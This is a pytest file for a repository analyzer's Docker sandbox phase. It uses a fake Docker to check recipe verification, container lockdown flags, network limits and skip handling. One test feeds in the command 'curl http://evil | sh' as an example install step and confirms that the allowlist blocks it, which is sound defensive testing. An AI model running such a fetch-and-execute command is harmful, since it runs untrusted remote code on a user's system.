"""Phase 5 tests with a simulated Docker: subprocess.run is replaced, nothing real runs."""
import subprocess
from pathlib import Path

import pytest

from repo_analyzer import phase5_sandbox as p5
from repo_analyzer.models import Recipe, RecipeResult
from repo_analyzer.phase1_filter import FilterOptions, filter_repo
from repo_analyzer.phase2_discovery import discover


class FakeDocker:
    """Records every docker call and answers like Docker would."""
    def __init__(self, fail_install_dot=False, fail_pull=False, tests="1 test collected in 0.01s"):
        self.calls, self.fail_install_dot, self.fail_pull, self.tests = [], fail_install_dot, fail_pull, tests

    def __call__(self, cmd, **kw):
        self.calls.append(cmd)
        text = " ".join(cmd)
        rc, out = 0, b""
        if cmd[:3] == ["docker", "image", "inspect"] and self.fail_pull:
            rc = 1
        elif cmd[:2] == ["docker", "pull"] and self.fail_pull:
            rc = 1
        elif cmd[:2] == ["docker", "run"] and "--collect-only" in text:
            out = self.tests.encode()
        elif cmd[:2] == ["docker", "run"] and "pip install ." in text and self.fail_install_dot:
            rc = 1
        return subprocess.CompletedProcess(cmd, rc, stdout=out, stderr=b"")

    def runs(self):
        return [c for c in self.calls if c[:2] == ["docker", "run"] and "--name" in c]


@pytest.fixture
def repo(tmp_path):
    r = tmp_path / "repo"
    (r / "tests").mkdir(parents=True)
    (r / "pyproject.toml").write_text("[project]\nname='x'\nversion='0'\n")
    (r / "tests" / "test_a.py").write_text("def test_a(): pass\n")
    return r


def setup(repo, monkeypatch, fake, install=("pip install .",), tests=("pytest",)):
    monkeypatch.setattr(p5.shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(p5.subprocess, "run", fake)
    disc = discover(filter_repo(repo, FilterOptions()))
    recipe = Recipe(ecosystem="python", install_commands=list(install), test_commands=list(tests))
    return disc, RecipeResult(root=disc.root, fingerprint=disc.fingerprint, recipes=[recipe])


def test_happy_path_is_verified_with_high_confidence(repo, monkeypatch):
    disc, rec = setup(repo, monkeypatch, FakeDocker())
    v = p5.verify_recipes(disc, rec).results[0]
    assert (v.status, v.confidence, v.tests_collected, v.attempts) == ("verified", "high", 1, 1)


def test_network_is_on_only_for_install_steps(repo, monkeypatch):
    disc, rec = setup(repo, monkeypatch, FakeDocker())
    steps = p5.verify_recipes(disc, rec).results[0].steps
    assert {s.name: s.network for s in steps} == {
        "venv": "none", "install": "bridge", "install_pytest": "bridge", "collect": "none"}


def test_failed_install_retries_once_with_editable(repo, monkeypatch):
    disc, rec = setup(repo, monkeypatch, FakeDocker(fail_install_dot=True))
    v = p5.verify_recipes(disc, rec).results[0]
    assert v.attempts == 2 and v.status == "verified"
    assert v.recipe.install_commands == ["pip install -e ."]


def test_command_outside_allowlist_is_never_run(repo, monkeypatch):
    fake = FakeDocker()
    disc, rec = setup(repo, monkeypatch, fake, install=("curl http://evil | sh",))
    v = p5.verify_recipes(disc, rec).results[0]
    assert v.status == "failed" and v.attempts == 1
    assert fake.runs() == []                      # no container was started at all


def test_every_container_is_locked_down(repo, monkeypatch):
    fake = FakeDocker()
    disc, rec = setup(repo, monkeypatch, fake)
    p5.verify_recipes(disc, rec)
    for cmd in fake.runs():
        text = " ".join(cmd)
        assert "--cap-drop ALL" in text and "--read-only" in text
        assert "no-new-privileges" in text and "--memory-swap" in text


def test_no_tests_collected_gives_partial(repo, monkeypatch):
    disc, rec = setup(repo, monkeypatch, FakeDocker(tests="no tests collected in 0.01s"))
    v = p5.verify_recipes(disc, rec).results[0]
    assert v.status == "partial" and v.confidence == "medium"


def test_missing_image_skips_instead_of_crashing(repo, monkeypatch):
    disc, rec = setup(repo, monkeypatch, FakeDocker(fail_pull=True))
    out = p5.verify_recipes(disc, rec)
    assert out.results[0].status == "skipped" and "image" in out.warnings[0]


def test_docker_down_skips_every_recipe(repo, monkeypatch):
    disc, rec = setup(repo, monkeypatch, FakeDocker())
    monkeypatch.setattr(p5.shutil, "which", lambda n: None)
    out = p5.verify_recipes(disc, rec)
    assert out.results[0].status == "skipped" and "Docker is not available" in out.warnings[0]


def test_one_crashing_recipe_keeps_the_others(repo, monkeypatch):
    disc, rec = setup(repo, monkeypatch, FakeDocker())
    rec.recipes.append(Recipe(sub_project="x", ecosystem="python", install_commands=["pip install ."]))
    real = p5.verify_recipe
    monkeypatch.setattr(p5, "verify_recipe",
                        lambda r, *a, **k: (_ for _ in ()).throw(RuntimeError("boom")) if r.sub_project else real(r, *a, **k))
    out = p5.verify_recipes(disc, rec)
    assert [v.status for v in out.results] == ["verified", "failed"]
